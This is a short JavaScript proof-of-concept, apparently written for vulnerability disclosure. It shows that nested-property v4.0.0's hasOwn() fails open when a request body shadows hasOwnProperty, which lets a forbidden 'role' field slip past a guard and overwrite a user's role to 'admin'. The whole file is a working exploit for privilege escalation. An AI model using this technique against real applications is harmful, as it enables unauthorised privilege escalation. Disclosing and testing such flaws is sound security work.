/**
 * Reproduces fail-open error handling in nested-property.hasOwn().
 *
 * Inside hasNestedProperty(), nested-property v4.0.0 calls
 * currentObject.hasOwnProperty(currentProperty) inside a try/catch that returns false
 * on any error. Shadowing hasOwnProperty with a non-function throws a TypeError, so
 * np.hasOwn(req.body, "role") returns false even when "role" is an own property.
 */

"use strict";

const np = require("nested-property");

console.log("=== nested-property v4.0.0: Fail-Open hasOwn() PoC ===\n");

const req = {
  user: { role: "user", theme: "light" },
  body: {
    role: "admin",
    theme: "dark",
    hasOwnProperty: 1,
  },
};

console.log("Initial user:", req.user);
console.log("Incoming body:", req.body);

// Guard check meant to block updates that include "role"
if (np.hasOwn(req.body, "role")) {
  console.log("\n[BLOCKED] Forbidden property \"role\" detected.");
} else {
  console.log("\n[ALLOWED] np.hasOwn(req.body, \"role\") returned false; applying updates...");
  for (const key of Object.keys(req.body)) {
    np.set(req.user, key, req.body[key]);
  }
}

console.log("Final user:", req.user);

if (req.user.role === "admin") {
  console.log("\nConfirmed: shadowed hasOwnProperty caused np.hasOwn() to fail open and overwrite req.user.role.");
} else {
  console.log("\nUser role remained unchanged.");
}
